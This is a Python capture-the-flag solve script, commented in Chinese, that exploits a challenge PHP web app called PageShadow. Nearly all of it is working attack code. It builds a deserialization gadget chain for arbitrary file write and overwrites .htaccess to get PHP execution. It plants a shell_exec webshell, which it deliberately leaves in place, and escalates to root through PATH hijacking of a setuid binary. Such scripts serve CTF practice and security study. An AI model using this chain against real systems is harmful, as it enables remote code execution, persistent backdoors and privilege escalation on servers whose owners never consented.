#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
jdxab CTF - 25 页影 (PageShadow 审计快照台) 一键 exp

利用链:
  1. /export?r=<id> 泄露 PHP serialize() 结构 -> 得知 Snapshot/Exporter/Path 关系
  2. /import 对上传 .snap 做 unserialize(allowed_classes=[...])
     Snapshot::__destruct -> Exporter::flush -> file_put_contents(Path, buffer)
     任意文件写入 /var/www/html/uploads/
  3. inc/bootstrap.php 的 ps_upload_guard() 只有 60s TTL,
     写自己的 .htaccess 抢窗口让 .lcs 被当 PHP 执行
  4. setuid /usr/local/bin/ps-stamp 用 execlp("gzip") 且不清 PATH -> PATH 劫持拿 euid=0
     读 /flag

用法:
  python solve.py                 # 默认靶机
  python solve.py http://host:80  # 指定靶机
"""

import base64
import json
import os
import re
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
import uuid

HOST = sys.argv[1].rstrip('/') if len(sys.argv) > 1 else \
    'http://28650ae0c4a59d73b6bdd957dcb4bfc1.ctf.jdxab.ltsec.com'

SNAP_ID = 'snap-20261109'
SHELL_NAME = 'psrun.lcs'
HT_NAME = '.htaccess'

# ---------------------------------------------------------------- php serialize

def ser_str(v):
    return 's:%d:"%s";' % (len(v.encode('latin1')), v)


def ser_int(v):
    return 'i:%d;' % v


def ser_bool(v):
    return 'b:%d;' % (1 if v else 0)


def build_snap(label, base, relative, buffer, audit=False):
    """构造 App\\Core\\Snapshot 序列化串"""
    path = 'O:16:"App\\Storage\\Path":2:{' \
        + ser_str('\x00App\\Storage\\Path\x00base') + ser_str(base) \
        + ser_str('\x00App\\Storage\\Path\x00relative') + ser_str(relative) + '}'

    exporter = 'O:17:"App\\Core\\Exporter":3:{' \
        + ser_str('\x00*\x00target') + path \
        + ser_str('\x00*\x00buffer') + ser_str(buffer) \
        + ser_str('\x00App\\Core\\Exporter\x00audit') + ser_bool(audit) + '}'

    snap = 'O:17:"App\\Core\\Snapshot":3:{' \
        + ser_str('\x00*\x00exporter') + exporter \
        + ser_str('\x00*\x00label') + ser_str(label) \
        + ser_str('\x00*\x00createdAt') + ser_int(int(time.time())) + '}'

    return snap.encode('latin1')


# ---------------------------------------------------------------- http helpers

def http_get(path, raw=False):
    url = HOST + path
    try:
        with urllib.request.urlopen(url, timeout=25) as r:
            body = r.read()
            return r.status, (body if raw else body.decode('utf-8', 'replace'))
    except urllib.error.HTTPError as e:
        body = e.read()
        return e.code, (body if raw else body.decode('utf-8', 'replace'))


def http_post_snap(data, filename='import.snap'):
    boundary = '----ps' + uuid.uuid4().hex
    body = b''
    body += ('--%s\r\n' % boundary).encode()
    body += ('Content-Disposition: form-data; name="snapshot"; filename="%s"\r\n' % filename).encode()
    body += b'Content-Type: application/octet-stream\r\n\r\n'
    body += data + b'\r\n'
    body += ('--%s--\r\n' % boundary).encode()
    req = urllib.request.Request(HOST + '/import', data=body, method='POST')
    req.add_header('Content-Type', 'multipart/form-data; boundary=%s' % boundary)
    try:
        with urllib.request.urlopen(req, timeout=30) as r:
            return r.status, r.read().decode('utf-8', 'replace')
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode('utf-8', 'replace')


def msg_of(html):
    m = re.search(r'<p class="(ok|warn)">(.*?)</p>', html, re.S)
    return (m.group(1), m.group(2).strip()) if m else (None, '')


def upload(base, relative, content, label='p'):
    data = build_snap(label, base, relative, content)
    st, html = http_post_snap(data)
    return msg_of(html)


def sh(cmd):
    """通过 webshell 执行命令"""
    st, body = http_get('/uploads/%s?c=%s' % (SHELL_NAME, urllib.parse.quote(cmd)))
    return body.replace('PSOK', '', 1)


# ---------------------------------------------------------------- exploit

def main():
    print('[*] target: %s' % HOST)

    # step 1: 确认序列化泄露（也是证明 import 用的是同一套类）
    st, blob = http_get('/export?r=' + SNAP_ID, raw=True)
    assert st == 200 and blob.startswith(b'O:17:"App\\Core\\Snapshot"'), \
        'export 未返回预期序列化串 (HTTP %s)' % st
    print('[+] step1 serialize leak ok (%d bytes)' % len(blob))

    # step 2: 验证任意文件写入
    mark = 'PSWRITE_' + uuid.uuid4().hex[:8]
    kind, m = upload('/var/www/html/uploads', 'pscheck.txt', mark, 'check')
    assert kind == 'ok', 'import 失败: %s' % m
    st, back = http_get('/uploads/pscheck.txt')
    assert back == mark, '任意写入未生效: %r' % back[:60]
    print('[+] step2 arbitrary file write ok')

    # step 3: 覆盖 uploads/.htaccess, 让 .lcs 当 PHP 执行
    ht = (
        'AddType application/x-httpd-php .lcs\n'
        'AddHandler application/x-httpd-php .lcs\n'
        'php_flag engine on\n'
    )
    kind, m = upload('/var/www/html/uploads', HT_NAME, ht, 'guard')
    assert kind == 'ok', '.htaccess 写入失败: %s' % m

    php = '<?php echo "PSOK"; echo shell_exec($_GET["c"]); ?>'
    kind, m = upload('/var/www/html/uploads', SHELL_NAME, php, 'shell')
    assert kind == 'ok', 'webshell 写入失败: %s' % m

    out = sh('id')
    assert 'www-data' in out, 'webshell 未执行 (PHP 未生效): %r' % out[:120]
    print('[+] step3 rce ok -> %s' % out.strip())

    # step 4: setuid ps-stamp + PATH 劫持提权
    #  payload 只用 os 模块（镜像里 python3-minimal 没有 shutil）
    hijack = (
        '#!/usr/bin/python3\n'
        'import os\n'
        'fd = os.open("/flag", os.O_RDONLY)\n'
        'data = os.read(fd, 4096)\n'
        'os.close(fd)\n'
        'w = os.open("/tmp/ps_flag.txt", os.O_WRONLY | os.O_CREAT | os.O_TRUNC, 0o644)\n'
        'os.write(w, data)\n'
        'os.close(w)\n'
        'os._exit(0)\n'
    )
    sh('rm -f /tmp/ps_flag.txt')
    sh("cd /var/www/html/uploads && rm -f gzip && cat > gzip <<'PS_EOF'\n" + hijack + 'PS_EOF')
    sh('chmod 755 /var/www/html/uploads/gzip')
    print('[+] step4 hijack planted')

    out = sh('cd /tmp && PATH=/var/www/html/uploads:/usr/bin:/bin '
             '/usr/local/bin/ps-stamp %s 2>&1; echo rc=$?' % SNAP_ID)
    print('    ps-stamp: %s' % out.strip().replace('\n', ' | '))

    flag = sh('cat /tmp/ps_flag.txt 2>/dev/null')
    flag = flag.strip()
    if not flag:
        print('[-] 提权失败，尝试直接读 /flag')
        flag = sh('cat /flag 2>/dev/null').strip()

    # 清理劫持文件（留 shell 供后续，按需删除）
    sh('rm -f /var/www/html/uploads/gzip')

    m = re.search(r'flag\{[^}]+\}', flag)
    if not m:
        print('[-] 未取到 flag: %r' % flag[:200])
        return 1

    print('[+] FLAG: %s' % m.group(0))
    here = os.path.dirname(os.path.abspath(__file__))
    open(os.path.join(here, 'flag.txt'), 'w', encoding='utf-8').write(m.group(0) + '\n')
    return 0


if __name__ == '__main__':
    sys.exit(main())
